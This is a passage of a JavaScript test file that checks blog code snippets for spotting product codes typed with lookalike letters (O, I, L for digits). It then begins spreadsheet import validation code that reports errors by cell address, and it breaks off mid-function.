  });
}

const ldSrc = "// Letters people type for a digit. Codes are compared in uppercase,\n// so a lowercase l (which looks like 1) arrives here as \"L\".\nconst LOOKALIKES = { O: \"0\", I: \"1\", L: \"1\" };\n\n// Opt-in: S, B and Z are common letters in codes, so these pairs give more\n// false alarms. Add them when you see these mixups in your own files.\nconst MORE_LOOKALIKES = { S: \"5\", B: \"8\", Z: \"2\" };\n\n// Codes that differ only by lookalike characters get the same key.\n// Use it to compare codes, never to save or show them.\nfunction lookalikeKey(code, map = LOOKALIKES) {\n  return [...code.toUpperCase()].map((char) => map[char] ?? char).join(\"\");\n}\n" + "\n" + "// Your code format: ASCII letters and digits in groups joined by single hyphens.\nconst CODE_PATTERN = /^[A-Za-z0-9]+(-[A-Za-z0-9]+)*$/;\n\n// codes: the cells of the imported code column, in file order.\n// stored: the codes already in your database.\n// Returns one result per cell, in the same order, with a status:\n//   \"match\"     - the code is stored (ignoring case)\n//   \"lookalike\" - not stored, but looks like a stored code or another cell's code\n//   \"new\"       - not stored and looks like nothing else\n//   \"error\"     - empty, or not in your code format\nfunction checkProductCodes(codes, stored, map = LOOKALIKES) {\n  const storedCodes = new Set();\n  const storedByKey = new Map(); // key -> stored codes with that key\n  for (const value of stored) {\n    const code = String(value).trim().toUpperCase();\n    if (storedCodes.has(code)) continue;\n    storedCodes.add(code);\n    const key = lookalikeKey(code, map);\n    if (!storedByKey.has(key)) storedByKey.set(key, []);\n    storedByKey.get(key).push(code);\n  }\n\n  const cells = codes.map((value) => {\n    const typed = String(value ?? \"\").trim();\n    if (typed === \"\") return { status: \"error\", message: \"empty\" };\n    // Test the format before uppercasing: toUpperCase turns some\n    // non-ASCII letters, such as the dotless \"\\u0131\", into ASCII ones.\n    if (!CODE_PATTERN.test(typed)) return { status: \"error\", message: \"not a valid code\" };\n    return { code: typed.toUpperCase() };\n  });\n\n  // Cells whose code is not stored, grouped by key, to compare them with each other.\n  const newByKey = new Map(); // key -> indexes into codes\n  cells.forEach((cell, index) => {\n    if (cell.status || storedCodes.has(cell.code)) return;\n    const key = lookalikeKey(cell.code, map);\n    if (!newByKey.has(key)) newByKey.set(key, []);\n    newByKey.get(key).push(index);\n  });\n\n  return cells.map((cell) => {\n    if (cell.status) return cell;\n    const { code } = cell;\n    if (storedCodes.has(code)) return { code, status: \"match\" };\n    const key = lookalikeKey(code, map);\n    const similarStored = storedByKey.get(key) ?? [];\n    // Other cells spelled differently; exact repeats of this code are not listed.\n    const similarCells = newByKey.get(key).filter((other) => cells[other].code !== code);\n    if (similarStored.length === 0 && similarCells.length === 0) return { code, status: \"new\" };\n    return { code, status: \"lookalike\", similarStored, similarCells };\n  });\n}\n";
const ldMore = { ...LOOKALIKES, ...MORE_LOOKALIKES };
const ldStatus = (imported, stored, map) => checkProductCodes([imported], [stored], map)[0].status;

ok("ld: the problem lines give what the comment says", () => {
  const src = "const stored = [\"SKU-10\", \"AB-200\"];\nconst imported = [\"SKU-IO\", \"sku-lo\", \"AB-2OO\"]; // letters I, l and O, not digits\n\nimported.filter((code) => stored.includes(code.toUpperCase())); // [] - none match\n";
  assert.deepStrictEqual(new Function(src.replace(/\nimported\.filter/, "\nreturn imported.filter"))(), []);
  for (const code of ["SKU-IO", "sku-lo"]) assert.strictEqual(lookalikeKey(code), lookalikeKey("SKU-10"));
  assert.strictEqual(lookalikeKey("AB-2OO"), lookalikeKey("AB-200"));
});
ok("ld: lookalikeKey", () => {
  assert.strictEqual(lookalikeKey("sku-lo"), "SKU-10");
  assert.strictEqual(lookalikeKey("BOX-7"), "B0X-7");
  assert.strictEqual(lookalikeKey("SKU-L1"), "SKU-11");
  assert.strictEqual(lookalikeKey("i"), "1");
  assert.strictEqual(lookalikeKey("SKU-5"), "SKU-5");
  assert.strictEqual(lookalikeKey("SB-Z", ldMore), "58-2");
  assert.strictEqual(lookalikeKey("Q-D"), "Q-D");
  assert.strictEqual(lookalikeKey(""), "");
  // Idempotent and case-blind, so stored and imported codes compare by one rule.
  for (const c of ["sku-lo", "AB-2OO", "BOX-7", "zz-sb-1", "a"]) {
    for (const m of [LOOKALIKES, ldMore]) {
      assert.strictEqual(lookalikeKey(lookalikeKey(c, m), m), lookalikeKey(c, m), c);
      assert.strictEqual(lookalikeKey(c.toLowerCase(), m), lookalikeKey(c.toUpperCase(), m), c);
    }
  }
  // The map keys are uppercase ASCII letters and the values digits.
  for (const m of [LOOKALIKES, MORE_LOOKALIKES]) for (const [k, v] of Object.entries(m)) assert(/^[A-Z]$/.test(k) && /^[0-9]$/.test(v));
});
ok("ld: example prints what the comments say", () => {
  const src = "const stored = [\"SKU-10\", \"AB-200\", \"BOX-7\"];\nconst column = [\"sku-10\", \"SKU-IO\", \"B0X-7\", \"CD-11\", \"cd-1l\", \"CD-11\", \"\", \"SKU 10\"];\n\ncheckProductCodes(column, stored).forEach((result, index) => {\n  console.log(index, JSON.stringify(result));\n});\n// 0 {\"code\":\"SKU-10\",\"status\":\"match\"}\n// 1 {\"code\":\"SKU-IO\",\"status\":\"lookalike\",\"similarStored\":[\"SKU-10\"],\"similarCells\":[]}\n// 2 {\"code\":\"B0X-7\",\"status\":\"lookalike\",\"similarStored\":[\"BOX-7\"],\"similarCells\":[]}\n// 3 {\"code\":\"CD-11\",\"status\":\"lookalike\",\"similarStored\":[],\"similarCells\":[4]}\n// 4 {\"code\":\"CD-1L\",\"status\":\"lookalike\",\"similarStored\":[],\"similarCells\":[3,5]}\n// 5 {\"code\":\"CD-11\",\"status\":\"lookalike\",\"similarStored\":[],\"similarCells\":[4]}\n// 6 {\"status\":\"error\",\"message\":\"empty\"}\n// 7 {\"status\":\"error\",\"message\":\"not a valid code\"}\n";
  const lines = [];
  new Function("checkProductCodes", "console", src)(checkProductCodes, { log: (...a) => lines.push(a.join(" ")) });
  const want = src.split("\n").filter((l) => /^\/\/ \d/.test(l)).map((l) => l.slice(3));
  assert.strictEqual(want.length, 8);
  assert.deepStrictEqual(lines, want);
});
ok("ld: message example gives what the comments say", () => {
  const src = "const stored = [\"SKU-10\", \"AB-200\", \"BOX-7\"];\nconst column = [\"sku-10\", \"SKU-IO\", \"B0X-7\", \"CD-11\", \"cd-1l\", \"CD-11\", \"\", \"SKU 10\"];\n\ncheckProductCodes(column, stored).forEach((result, index) => {\n  console.log(index, JSON.stringify(result));\n});\n// 0 {\"code\":\"SKU-10\",\"status\":\"match\"}\n// 1 {\"code\":\"SKU-IO\",\"status\":\"lookalike\",\"similarStored\":[\"SKU-10\"],\"similarCells\":[]}\n// 2 {\"code\":\"B0X-7\",\"status\":\"lookalike\",\"similarStored\":[\"BOX-7\"],\"similarCells\":[]}\n// 3 {\"code\":\"CD-11\",\"status\":\"lookalike\",\"similarStored\":[],\"similarCells\":[4]}\n// 4 {\"code\":\"CD-1L\",\"status\":\"lookalike\",\"similarStored\":[],\"similarCells\":[3,5]}\n// 5 {\"code\":\"CD-11\",\"status\":\"lookalike\",\"similarStored\":[],\"similarCells\":[4]}\n// 6 {\"status\":\"error\",\"message\":\"empty\"}\n// 7 {\"status\":\"error\",\"message\":\"not a valid code\"}\n".split("\n\ncheckProductCodes(")[0] + "\n" + "// headerRows: rows above the data in the file, so messages use the row\n// numbers the user sees in Excel (index 0 with one header row is row 2).\n// A code repeated on many rows is named once, with at most maxRows rows.\n// results: everything checkProductCodes returned; result: one lookalike among them.\nfunction lookalikeMessage(result, results, headerRows = 1, maxRows = 3) {\n  if (result.status !== \"lookalike\") return \"\";\n  const rowsByCode = new Map(); // other code -> its row numbers\n  for (const index of result.similarCells) {\n    const code = results[index].code;\n    if (!rowsByCode.has(code)) rowsByCode.set(code, []);\n    rowsByCode.get(code).push(index + headerRows + 1);\n  }\n  const parts = result.similarStored.map((code) => `existing code ${code}`);\n  for (const [code, rows] of rowsByCode) {\n    const more = rows.length > maxRows ? ` and ${rows.length - maxRows} more` : \"\";\n    const label = rows.length > 1 ? \"rows\" : \"row\";\n    parts.push(`${code} in ${label} ${rows.slice(0, maxRows).join(\", \")}${more}`);\n  }\n  return `${result.code} looks like ${parts.join(\", \")}. Check that it is the code you mean.`;\n}\n\nconst results = checkProductCodes(column, stored);\nlookalikeMessage(results[1], results);\n// \"SKU-IO looks like existing code SKU-10. Check that it is the code you mean.\"\nlookalikeMessage(results[4], results);\n// \"CD-1L looks like CD-11 in rows 5, 7. Check that it is the code you mean.\"\n";
  const out = new Function("checkProductCodes", src.replace(/\nlookalikeMessage\(results\[1\], results\);/, "\nconst a = lookalikeMessage(results[1], results);").replace(/\nlookalikeMessage\(results\[4\], results\);/, "\nconst b = lookalikeMessage(results[4], results);") + "\nreturn [a, b, lookalikeMessage];")(checkProductCodes);
  const want = "// headerRows: rows above the data in the file, so messages use the row\n// numbers the user sees in Excel (index 0 with one header row is row 2).\n// A code repeated on many rows is named once, with at most maxRows rows.\n// results: everything checkProductCodes returned; result: one lookalike among them.\nfunction lookalikeMessage(result, results, headerRows = 1, maxRows = 3) {\n  if (result.status !== \"lookalike\") return \"\";\n  const rowsByCode = new Map(); // other code -> its row numbers\n  for (const index of result.similarCells) {\n    const code = results[index].code;\n    if (!rowsByCode.has(code)) rowsByCode.set(code, []);\n    rowsByCode.get(code).push(index + headerRows + 1);\n  }\n  const parts = result.similarStored.map((code) => `existing code ${code}`);\n  for (const [code, rows] of rowsByCode) {\n    const more = rows.length > maxRows ? ` and ${rows.length - maxRows} more` : \"\";\n    const label = rows.length > 1 ? \"rows\" : \"row\";\n    parts.push(`${code} in ${label} ${rows.slice(0, maxRows).join(\", \")}${more}`);\n  }\n  return `${result.code} looks like ${parts.join(\", \")}. Check that it is the code you mean.`;\n}\n\nconst results = checkProductCodes(column, stored);\nlookalikeMessage(results[1], results);\n// \"SKU-IO looks like existing code SKU-10. Check that it is the code you mean.\"\nlookalikeMessage(results[4], results);\n// \"CD-1L looks like CD-11 in rows 5, 7. Check that it is the code you mean.\"\n".split("\n").filter((l) => l.startsWith('// "')).map((l) => JSON.parse(l.slice(3)));
  assert.deepStrictEqual(out.slice(0, 2), want);
  // With two title rows above the header, cell 0 is row 4.
  assert.match(out[2]({ code: "X", status: "lookalike", similarStored: [], similarCells: [0] }, [{ code: "CD-11" }], 3), /CD-11 in row 4\./);
  // Other statuses give no message instead of throwing.
  for (const r of checkProductCodes(["SKU-10", "NEW-1", ""], ["SKU-10"])) assert.strictEqual(out[2](r, []), "");
  // A code on many rows is named once; lowercase spellings join their uppercase code.
  const many = ["CD-1L", ...Array(300).fill("CD-11"), "cd-11", "CD-I1"];
  const res = checkProductCodes(many, []);
  assert.strictEqual(out[2](res[0], res), "CD-1L looks like CD-11 in rows 3, 4, 5 and 298 more, CD-I1 in row 304. Check that it is the code you mean.");
  assert.strictEqual(out[2](res[0], res, 1, 500).match(/, /g).length, 301);
  assert.strictEqual(out[2]({ code: "A", status: "lookalike", similarStored: ["B", "C"], similarCells: [] }, []), "A looks like existing code B, existing code C. Check that it is the code you mean.");
});
ok("ld: SheetJS gives a number for a cell shown as 0010 unless raw: false", () => {
  const X = require(process.env.XLSX_MODULE || "xlsx");
  const sheet = { "!ref": "A1:A2", A1: { t: "s", v: "Code" }, A2: { t: "n", v: 10, z: "0000" } };
  assert.deepStrictEqual(X.utils.sheet_to_json(sheet), [{ Code: 10 }]);
  assert.deepStrictEqual(X.utils.sheet_to_json(sheet, { raw: false }), [{ Code: "0010" }]);
  assert.deepStrictEqual(checkProductCodes([10], ["10", "0010"]), [{ code: "10", status: "match" }]);
  assert.deepStrictEqual(checkProductCodes(["0010"], ["10", "0010"]), [{ code: "0010", status: "match" }]);
});
ok("ld: every table row matches the code", () => {
  for (const [stored, imported, def, more] of [["SKU-10", "sku-10", "match", "match"], ["SKU-10", "SKU-IO", "lookalike", "lookalike"], ["SKU-10", "sku-lo", "lookalike", "lookalike"], ["AB-200", "AB-2OO", "lookalike", "lookalike"], ["BOX-7", "B0X-7", "lookalike", "lookalike"], ["SKU-11", "SKU-L1", "lookalike", "lookalike"], ["SKU-5", "SKU-S", "new", "lookalike"], ["AB-8", "AB-B", "new", "lookalike"], ["SKU-00", "SKU-Q0", "new", "new"], ["SKU-10", "SKU-01", "new", "new"], ["SKU-10", "SKU-1O0", "new", "new"], ["SKU-10", "SKU 10", "error", "error"]]) {
    assert.strictEqual(ldStatus(imported, stored), def, stored + " / " + imported);
    assert.strictEqual(ldStatus(imported, stored, ldMore), more, stored + " / " + imported + " (more)");
  }
});
ok("ld: rejects what it must", () => {
  const r = (v) => checkProductCodes([v], ["SKU-10"])[0];
  assert.deepStrictEqual(r(""), { status: "error", message: "empty" });
  assert.deepStrictEqual(r("   "), { status: "error", message: "empty" });
  assert.deepStrictEqual(r(null), { status: "error", message: "empty" });
  assert.deepStrictEqual(r(undefined), { status: "error", message: "empty" });
  assert.deepStrictEqual(r("\u00a0"), { status: "error", message: "empty" });
  for (const bad of ["SKU 10", "SKU--10", "-SKU", "SKU-", "sku\u01310", "sku-\u0131o", "\uff33\uff2b\uff35-10", "SKU\u201310", "SKU-1\u200b0", "SKU_10", "SKU-1\u039f"]) {
    assert.deepStrictEqual(r(bad), { status: "error", message: "not a valid code" }, JSON.stringify(bad));
  }
  // Why the pattern runs before toUpperCase: the dotless i uppercases to ASCII I.
  assert.strictEqual("sku\u01310".toUpperCase(), "SKUI0");
  assert(CODE_PATTERN.test("SKUI0") && !CODE_PATTERN.test("sku\u01310"));
  // Trimmed and uppercased; numbers from spreadsheet cells are accepted.
  assert.deepStrictEqual(r("  sku-10 "), { code: "SKU-10", status: "match" });
  assert.deepStrictEqual(checkProductCodes([123], []), [{ code: "123", status: "new" }]);
  assert.deepStrictEqual(checkProductCodes([], ["SKU-10"]), []);
});
ok("ld: matches, lookalikes and repeats", () => {
  // Exact match wins even when a stored lookalike exists.
  assert.deepStrictEqual(checkProductCodes(["SKU-IO"], ["SKU-10", "SKU-IO"]), [{ code: "SKU-IO", status: "match" }]);
  assert.deepStrictEqual(checkProductCodes(["SKU-1O"], ["SKU-10", "SKU-IO"]), [{ code: "SKU-1O", status: "lookalike", similarStored: ["SKU-10", "SKU-IO"], similarCells: [] }]);
  // Stored codes are trimmed and listed once.
  assert.deepStrictEqual(checkProductCodes(["SKU-10"], [" SKU-10 "]), [{ code: "SKU-10", status: "match" }]);
  assert.deepStrictEqual(checkProductCodes(["SKU-1O"], ["sku-10", "SKU-10", " SKU-10"])[0].similarStored, ["SKU-10"]);
  // Letter-heavy codes: every O, I or L is a candidate.
  assert.strictEqual(checkProductCodes(["1OT-7"], ["LOT-7"])[0].status, "lookalike");
  // Stored codes in any case.
  assert.deepStrictEqual(checkProductCodes(["sku-10"], ["Sku-10"]), [{ code: "SKU-10", status: "match" }]);
  // Exact repeats of a new code are new, not lookalikes.
  assert.deepStrictEqual(checkProductCodes(["NEW-1", "new-1"], []), [{ code: "NEW-1", status: "new" }, { code: "NEW-1", status: "new" }]);
  // A matched cell is not listed as a similar cell of a lookalike.
  assert.deepStrictEqual(checkProductCodes(["SKU-10", "SKU-IO"], ["SKU-10"])[1], { code: "SKU-IO", status: "lookalike", similarStored: ["SKU-10"], similarCells: [] });
  // Both stored and in-file lookalikes are returned.
  assert.deepStrictEqual(checkProductCodes(["SKU-IO", "SKU-1O"], ["SKU-10"])[0], { code: "SKU-IO", status: "lookalike", similarStored: ["SKU-10"], similarCells: [1] });
  // Error cells do not take part.
  assert.deepStrictEqual(checkProductCodes(["", "AB-1"], [])[1], { code: "AB-1", status: "new" });
  // The default map is what the post says.
  assert.deepStrictEqual(LOOKALIKES, { O: "0", I: "1", L: "1" });
  assert.deepStrictEqual(MORE_LOOKALIKES, { S: "5", B: "8", Z: "2" });
});
ok("ld: storedLookalikeGroups example and edge cases", () => {
  const src = "// Groups of stored codes that differ only by lookalike characters.\nfunction storedLookalikeGroups(stored, map = LOOKALIKES) {\n  const byKey = new Map(); // key -> Set of codes\n  for (const value of stored) {\n    const code = String(value).trim().toUpperCase();\n    const key = lookalikeKey(code, map);\n    if (!byKey.has(key)) byKey.set(key, new Set());\n    byKey.get(key).add(code);\n  }\n  return [...byKey.values()].filter((group) => group.size > 1).map((group) => [...group]);\n}\n\nstoredLookalikeGroups([\"SKU-10\", \"SKU-IO\", \"sku-10\", \"AB-200\"]);\n// [[\"SKU-10\", \"SKU-IO\"]]\n";
  const fn = new Function("lookalikeKey", "LOOKALIKES", src.split("\n\nstoredLookalikeGroups(")[0] + "\nreturn storedLookalikeGroups;")(lookalikeKey, LOOKALIKES);
  assert(src.includes('storedLookalikeGroups(["SKU-10", "SKU-IO", "sku-10", "AB-200"]);\n// [["SKU-10", "SKU-IO"]]'));
  assert.deepStrictEqual(fn(["SKU-10", "SKU-IO", "sku-10", "AB-200"]), [["SKU-10", "SKU-IO"]]);
  assert.deepStrictEqual(fn([]), []);
  assert.deepStrictEqual(fn(["A-5", "A-S"]), []);
  assert.deepStrictEqual(fn([" SKU-10", "sku-1o "]), [["SKU-10", "SKU-1O"]]);
  assert.deepStrictEqual(fn(["A-5", "A-S"], { ...LOOKALIKES, ...MORE_LOOKALIKES }), [["A-5", "A-S"]]);
});
ok("ld: same results in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP ld chromium (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage();
    const codes = ["sku-10", "SKU-IO", "B0X-7", "CD-11", "cd-1l", "CD-11", "", "SKU 10", "sku\u01310", null, 123];
    const stored = ["SKU-10", "AB-200", "BOX-7"];
    const got = await page.evaluate(([src, codes, stored]) => new Function(src + "\nreturn checkProductCodes;")()(codes, stored), [ldSrc, codes, stored]);
    assert.deepStrictEqual(got, checkProductCodes(codes, stored));
  } finally { await browser.close(); }
});
ok("ld: snippets have no invisible or non-ASCII characters", () => {
  for (const s of ["const stored = [\"SKU-10\", \"AB-200\"];\nconst imported = [\"SKU-IO\", \"sku-lo\", \"AB-2OO\"]; // letters I, l and O, not digits\n\nimported.filter((code) => stored.includes(code.toUpperCase())); // [] - none match\n", "// Letters people type for a digit. Codes are compared in uppercase,\n// so a lowercase l (which looks like 1) arrives here as \"L\".\nconst LOOKALIKES = { O: \"0\", I: \"1\", L: \"1\" };\n\n// Opt-in: S, B and Z are common letters in codes, so these pairs give more\n// false alarms. Add them when you see these mixups in your own files.\nconst MORE_LOOKALIKES = { S: \"5\", B: \"8\", Z: \"2\" };\n\n// Codes that differ only by lookalike characters get the same key.\n// Use it to compare codes, never to save or show them.\nfunction lookalikeKey(code, map = LOOKALIKES) {\n  return [...code.toUpperCase()].map((char) => map[char] ?? char).join(\"\");\n}\n", "// Your code format: ASCII letters and digits in groups joined by single hyphens.\nconst CODE_PATTERN = /^[A-Za-z0-9]+(-[A-Za-z0-9]+)*$/;\n\n// codes: the cells of the imported code column, in file order.\n// stored: the codes already in your database.\n// Returns one result per cell, in the same order, with a status:\n//   \"match\"     - the code is stored (ignoring case)\n//   \"lookalike\" - not stored, but looks like a stored code or another cell's code\n//   \"new\"       - not stored and looks like nothing else\n//   \"error\"     - empty, or not in your code format\nfunction checkProductCodes(codes, stored, map = LOOKALIKES) {\n  const storedCodes = new Set();\n  const storedByKey = new Map(); // key -> stored codes with that key\n  for (const value of stored) {\n    const code = String(value).trim().toUpperCase();\n    if (storedCodes.has(code)) continue;\n    storedCodes.add(code);\n    const key = lookalikeKey(code, map);\n    if (!storedByKey.has(key)) storedByKey.set(key, []);\n    storedByKey.get(key).push(code);\n  }\n\n  const cells = codes.map((value) => {\n    const typed = String(value ?? \"\").trim();\n    if (typed === \"\") return { status: \"error\", message: \"empty\" };\n    // Test the format before uppercasing: toUpperCase turns some\n    // non-ASCII letters, such as the dotless \"\\u0131\", into ASCII ones.\n    if (!CODE_PATTERN.test(typed)) return { status: \"error\", message: \"not a valid code\" };\n    return { code: typed.toUpperCase() };\n  });\n\n  // Cells whose code is not stored, grouped by key, to compare them with each other.\n  const newByKey = new Map(); // key -> indexes into codes\n  cells.forEach((cell, index) => {\n    if (cell.status || storedCodes.has(cell.code)) return;\n    const key = lookalikeKey(cell.code, map);\n    if (!newByKey.has(key)) newByKey.set(key, []);\n    newByKey.get(key).push(index);\n  });\n\n  return cells.map((cell) => {\n    if (cell.status) return cell;\n    const { code } = cell;\n    if (storedCodes.has(code)) return { code, status: \"match\" };\n    const key = lookalikeKey(code, map);\n    const similarStored = storedByKey.get(key) ?? [];\n    // Other cells spelled differently; exact repeats of this code are not listed.\n    const similarCells = newByKey.get(key).filter((other) => cells[other].code !== code);\n    if (similarStored.length === 0 && similarCells.length === 0) return { code, status: \"new\" };\n    return { code, status: \"lookalike\", similarStored, similarCells };\n  });\n}\n", "const stored = [\"SKU-10\", \"AB-200\", \"BOX-7\"];\nconst column = [\"sku-10\", \"SKU-IO\", \"B0X-7\", \"CD-11\", \"cd-1l\", \"CD-11\", \"\", \"SKU 10\"];\n\ncheckProductCodes(column, stored).forEach((result, index) => {\n  console.log(index, JSON.stringify(result));\n});\n// 0 {\"code\":\"SKU-10\",\"status\":\"match\"}\n// 1 {\"code\":\"SKU-IO\",\"status\":\"lookalike\",\"similarStored\":[\"SKU-10\"],\"similarCells\":[]}\n// 2 {\"code\":\"B0X-7\",\"status\":\"lookalike\",\"similarStored\":[\"BOX-7\"],\"similarCells\":[]}\n// 3 {\"code\":\"CD-11\",\"status\":\"lookalike\",\"similarStored\":[],\"similarCells\":[4]}\n// 4 {\"code\":\"CD-1L\",\"status\":\"lookalike\",\"similarStored\":[],\"similarCells\":[3,5]}\n// 5 {\"code\":\"CD-11\",\"status\":\"lookalike\",\"similarStored\":[],\"similarCells\":[4]}\n// 6 {\"status\":\"error\",\"message\":\"empty\"}\n// 7 {\"status\":\"error\",\"message\":\"not a valid code\"}\n", "// headerRows: rows above the data in the file, so messages use the row\n// numbers the user sees in Excel (index 0 with one header row is row 2).\n// A code repeated on many rows is named once, with at most maxRows rows.\n// results: everything checkProductCodes returned; result: one lookalike among them.\nfunction lookalikeMessage(result, results, headerRows = 1, maxRows = 3) {\n  if (result.status !== \"lookalike\") return \"\";\n  const rowsByCode = new Map(); // other code -> its row numbers\n  for (const index of result.similarCells) {\n    const code = results[index].code;\n    if (!rowsByCode.has(code)) rowsByCode.set(code, []);\n    rowsByCode.get(code).push(index + headerRows + 1);\n  }\n  const parts = result.similarStored.map((code) => `existing code ${code}`);\n  for (const [code, rows] of rowsByCode) {\n    const more = rows.length > maxRows ? ` and ${rows.length - maxRows} more` : \"\";\n    const label = rows.length > 1 ? \"rows\" : \"row\";\n    parts.push(`${code} in ${label} ${rows.slice(0, maxRows).join(\", \")}${more}`);\n  }\n  return `${result.code} looks like ${parts.join(\", \")}. Check that it is the code you mean.`;\n}\n\nconst results = checkProductCodes(column, stored);\nlookalikeMessage(results[1], results);\n// \"SKU-IO looks like existing code SKU-10. Check that it is the code you mean.\"\nlookalikeMessage(results[4], results);\n// \"CD-1L looks like CD-11 in rows 5, 7. Check that it is the code you mean.\"\n", "// Groups of stored codes that differ only by lookalike characters.\nfunction storedLookalikeGroups(stored, map = LOOKALIKES) {\n  const byKey = new Map(); // key -> Set of codes\n  for (const value of stored) {\n    const code = String(value).trim().toUpperCase();\n    const key = lookalikeKey(code, map);\n    if (!byKey.has(key)) byKey.set(key, new Set());\n    byKey.get(key).add(code);\n  }\n  return [...byKey.values()].filter((group) => group.size > 1).map((group) => [...group]);\n}\n\nstoredLookalikeGroups([\"SKU-10\", \"SKU-IO\", \"sku-10\", \"AB-200\"]);\n// [[\"SKU-10\", \"SKU-IO\"]]\n"]) assert(/^[\x0a\x20-\x7e]*$/.test(s));
});
}

// --- blog/show-import-errors-by-cell-javascript ---
{
// Each check gets the trimmed text of one cell and returns { value } or
// { error }. The error completes a sentence that starts with the field's label.
// isEmail also returns a key: the lowercase address that unique fields compare.
const isEmail = (text) =>
  /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(text)
    ? { value: text, key: text.toLowerCase() }
    : { error: "is not an email address" };

const isDate = (text) => {
  const m = /^(\d{4})-(\d{2})-(\d{2})$/.exec(text);
  if (!m) return { error: "is not a date in the form YYYY-MM-DD" };
  const [year, month, day] = [Number(m[1]), Number(m[2]), Number(m[3])];
  // setUTCFullYear, unlike Date.UTC, keeps years 0-99 as written.
  const date = new Date(0);
  date.setUTCFullYear(year, month - 1, day);
  // It turns 2026-02-31 into March 3, so compare the parts back.
  const same = date.getUTCFullYear() === year
    && date.getUTCMonth() === month - 1
    && date.getUTCDate() === day;
  return same ? { value: text } : { error: "is not a real date" };
};

const isWholeNumber = (min, max) => (text) => {
  if (!/^-?\d+$/.test(text)) return { error: "is not a whole number" };
  const n = Number(text);
  if (!Number.isSafeInteger(n)) return { error: n > 0 ? "is too large" : "is too small" };
  if (n < min || n > max) {
    const [low, high] = [min, max].map((x) => x.toLocaleString("en-US"));
    return { error: `must be between ${low} and ${high}` };
  }
  return { value: n };
};

const FIELDS = [
  { key: "name", label: "Name", required: true, check: (text) => ({ value: text }) },
  { key: "email", label: "Email", required: true, unique: true, check: isEmail },
  { key: "signupDate", label: "Signup date", check: isDate },
  { key: "seats", label: "Seats", check: isWholeNumber(1, 10000) },
];

// 0 -> "A", 25 -> "Z", 26 -> "AA"
const columnLetter = (i) =>
  (i >= 26 ? columnLetter(Math.floor(i / 26) - 1) : "")
  + String.fromCharCode(65 + (i % 26));

// rows: arrays of cell values from your parser (strings, numbers or empty).
// headerIndex: which entry of rows is the header.
// columns: { fieldKey: index in each row }, from your column mapping step.
// Leave unmapped fields out (not -1 or null).
// origin: the sheet cell of rows[0][0], 0-based; A1 is { row: 0, col: 0 }.
function validateRows(rows, headerIndex, columns, fields, options = {}) {
  const { origin = { row: 0, col: 0 }, maxErrors = 1000 } = options;
  const result = {
    fileErrors: [], errors: [], moreErrors: 0, valid: [], badRows: [] };
  for (const field of fields) {
    if (field.required && columns[field.key] === undefined) {
      result.fileErrors.push(`No column for the required field "${field.label}".`);
    }
  }
  if (result.fileErrors.length) return result;

  const mapped = fields.filter((f) => columns[f.key] !== undefined);
  // For each unique field: converted value -> the cell where it was first seen.
  const seen = new Map(
    mapped.filter((f) => f.unique).map((f) => [f.key, new Map()]));
  for (let i = headerIndex + 1; i < rows.length; i++) {
    const row = rows[i] ?? [];
    const texts = mapped.map((f) => String(row[columns[f.key]] ?? "").trim());
    // A row is blank when its mapped cells are empty; other columns are ignored.
    if (texts.every((t) => t === "")) continue;

    const rowNumber = origin.row + i + 1; // the number a spreadsheet app shows
    const data = {};
    let rowHasError = false;
    mapped.forEach((field, f) => {
      const column = origin.col + columns[field.key];
      const cell = columnLetter(column) + rowNumber;
      const text = texts[f];
      const report = (message, note) => {
        rowHasError = true;
        // Past maxErrors, errors are only counted, so the list stays small.
        if (result.errors.length < maxErrors) {
          result.errors.push({ cell, rowNumber, columnIndex: column, label: field.label,
            value: text, message, note });
        } else {
          result.moreErrors++;
        }
      };
      if (text === "") {
        if (field.required) report("is empty");
        else data[field.key] = null;
        return;
      }
      const checked = field.check(text);
      if ("error" in checked) {
        report(checked.error);
        return;
      }
      const earlier = seen.get(field.key);
      if (earlier) {
        // The first occurrence counts even if its own row has another error.
        const key = String(checked.key ?? checked.value);
        if (earlier.has(key)) {
          report("is a duplicate", `first seen in ${earlier.get(key)}`);
          return;
        }
        earlier.set(key, cell);
      }
      data[field.key] = checked.value;
    });
    if (rowHasError) result.badRows.push(rowNumber);
    else result.valid.push({ rowNumber, data });
  }
  if (!result.valid.length && !result.badRows.length) {
    result.fileErrors.push("The file has no data rows.");
  }
  return result;
}

// Rows [14, 15, 16, 20] -> [{ from: 14, to: 16 }, { from: 20, to: 20 }]
function rowRanges(rowNumbers) {
  const ranges = [];
  for (const n of rowNumbers) {
    const last = ranges[ranges.length - 1];
    if (last && n <= last.to) continue; // the same row twice
    if (last && n === last.to + 1) last.to = n;
    else ranges.push({ from: n, to: n });
  }
  return ranges;
}

// A cell value in quotes, with quotes and line breaks escaped, cut at max
// characters. Counting graphemes (what a reader sees as one character)
// means an emoji is never cut in half.
// Without Intl.Segmenter, it falls back to code points.
const graphemes = typeof Intl.Segmenter === "function"
  ? new Intl.Segmenter(undefined, { granularity: "grapheme" }) : null;
function quoteValue(text, max = 40) {
  const chars = graphemes
    ? Array.from(graphemes.segment(text), (part) => part.segment)
    : Array.from(text);
  const short = chars.length > max ? chars.slice(0, max - 1).join("") + "…" : text;
  return JSON.stringify(short);
}

// One line per column and message, ordered by the first cell of each line
// (top to bottom, then left to right), so the list reads like the sheet:
// 'Signup date is not a real date: C3, C8 (2 cells; C3 is "2026-02-31")'
function summarizeErrors(errors, { maxRanges = 4 } = {}) {
  const groups = new Map();
  // Errors you add yourself may come in any order, so sort a copy first.
  const sorted = [...errors]
    .sort((a, b) => a.rowNumber - b.rowNumber || a.columnIndex - b.columnIndex);
  for (const e of sorted) {
    const key = `${e.columnIndex} ${e.message}`;
    // A group keeps its first error's fields: that cell is the example.
    if (!groups.has(key)) groups.set(key, { ...e, rows: [] });
    const rows = groups.get(key).rows;
    // A cell reported twice with the same message counts once.
    if (rows[rows.length - 1] !== e.rowNumber) rows.push(e.rowNumber);
  }
  return [...groups.values()]
    .sort((a, b) => a.rowNumber - b.rowNumber || a.columnIndex - b.columnIndex)
    .map((g) => {
      const letter = columnLetter(g.columnIndex);
      const ranges = rowRanges(g.rows);
      const shown = ranges.slice(0, maxRanges);
      const address = ({ from, to }) =>
        from === to ? `${letter}${from}` : `${letter}${from}:${letter}${to}`;
      let where = shown.map(address).join(", ");
      const listed = shown.reduce((sum, { from, to }) => sum + to - from + 1, 0);
      if (g.rows.length > listed) where += ` and ${g.rows.length - listed} more cells`;
